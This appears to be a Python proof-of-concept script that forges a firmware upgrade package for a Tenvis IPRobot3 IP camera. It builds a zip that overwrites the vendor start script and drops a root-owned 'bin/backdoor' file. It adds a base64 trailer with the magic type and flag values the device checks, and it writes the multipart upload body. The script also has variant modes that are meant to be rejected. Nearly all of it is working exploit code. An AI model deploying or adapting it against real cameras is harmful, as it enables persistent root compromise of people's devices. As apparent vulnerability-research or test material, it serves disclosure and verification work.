#!/usr/bin/env python3
"""Build the forged upgrade package and the multipart body for B10-05 (Tenvis IPRobot3).

usage: make_pkg.py <out_dir> <mode>

mode 0/1 : package "evil_V1.2.1.0.0.pkg" = zip + 128-byte trailer whose 48-byte
           base64 payload carries the fixed values ipc_server@0x24cbc compares:
           type 0x1002 (upgrade), flag 0x46567868 ('hxVF'), vendor string (never compared).
mode 2   : same, but flag = 0x46567869 (one bit flipped)  -> must be rejected
mode 3   : same, but type = 0x1001 (config restore) instead of 0x1002      -> must be rejected

The zip holds two attacker-chosen members: `mnt/mtd/ipc/run` (the vendor application
start script, replaced) and `bin/backdoor` (a path outside the application partition).
"""
import base64
import struct
import sys
import zipfile
import zlib
from pathlib import Path

out = Path(sys.argv[1])
mode = int(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)
name = "evil_V1.2.1.0.0.pkg"   # must start with the running version (vendor loader: V1.2.1.0)
pkg = out / name

payload_zip = out / "payload.zip"
run_sh = (
    b"#!/bin/sh\n"
    b"# replaced by the forged update package (PoC marker)\n"
    b"echo PWNED > /mnt/mtd/ipc/tmpfs/PWNED_BY_FORGED_UPDATE\n"
    b"exec /mnt/mtd/ipc/run_orig\n"
)
backdoor = b"#!/bin/sh\n# dropped by forged update package: arbitrary path write as root\nid\n"
with zipfile.ZipFile(payload_zip, "w", compression=zipfile.ZIP_STORED) as z:
    zi = zipfile.ZipInfo("mnt/mtd/ipc/run", date_time=(2026, 12, 29, 0, 0, 0))
    zi.external_attr = 0o100755 << 16
    z.writestr(zi, run_sh)
    zi = zipfile.ZipInfo("bin/backdoor", date_time=(2026, 12, 29, 0, 0, 0))
    zi.external_attr = 0o100755 << 16
    z.writestr(zi, backdoor)
zip_bytes = payload_zip.read_bytes()

if mode == 3:
    # well-formed trailer, but of the other kind: type 0x1001 (config restore) instead of 0x1002
    blob = struct.pack("<II", 0x1001, 0x46567868) + b"Tenvis".ljust(40, b"\0")
    b64 = base64.b64encode(blob)
    mark = struct.pack("<I", len(b64)) + b64.ljust(124, b"\0")
else:
    flag = 0x46567868 if mode != 2 else 0x46567869
    vendor = b"Tenvis"
    blob = struct.pack("<II", 0x1002, flag) + vendor.ljust(40, b"\0")
    assert len(blob) == 48
    b64 = base64.b64encode(blob)
    assert len(b64) == 64
    mark = struct.pack("<I", len(b64)) + b64.ljust(124, b"\0")
    assert len(mark) == 128
pkg.write_bytes(zip_bytes + mark)

boundary = b"----PoCBoundary"
part = (
    b"--" + boundary + b"\r\n"
    b'Content-Disposition: form-data; name="setting_file"; filename="' + name.encode() + b'"\r\n'
    b"Content-Type: application/octet-stream\r\n\r\n" + zip_bytes + mark + b"\r\n"
    b"--" + boundary + b"--\r\n"
)
(out / "body.bin").write_bytes(part)
print(f"mode={mode} pkg={name} zip={len(zip_bytes)}B pkg={len(zip_bytes) + len(mark)}B body={len(part)}B "
      f"trailer_len_field={struct.unpack_from('<I', mark[:4])[0]}")
dec = base64.b64decode(mark[4:4 + struct.unpack_from('<I', mark[:4])[0]])
print(f"trailer = u32 len + base64 -> {len(dec)} bytes: type=0x{struct.unpack_from('<I', dec, 0)[0]:x} "
      f"flag=0x{struct.unpack_from('<I', dec, 4)[0]:x} vendor={dec[8:].rstrip(bytes(1))!r}")
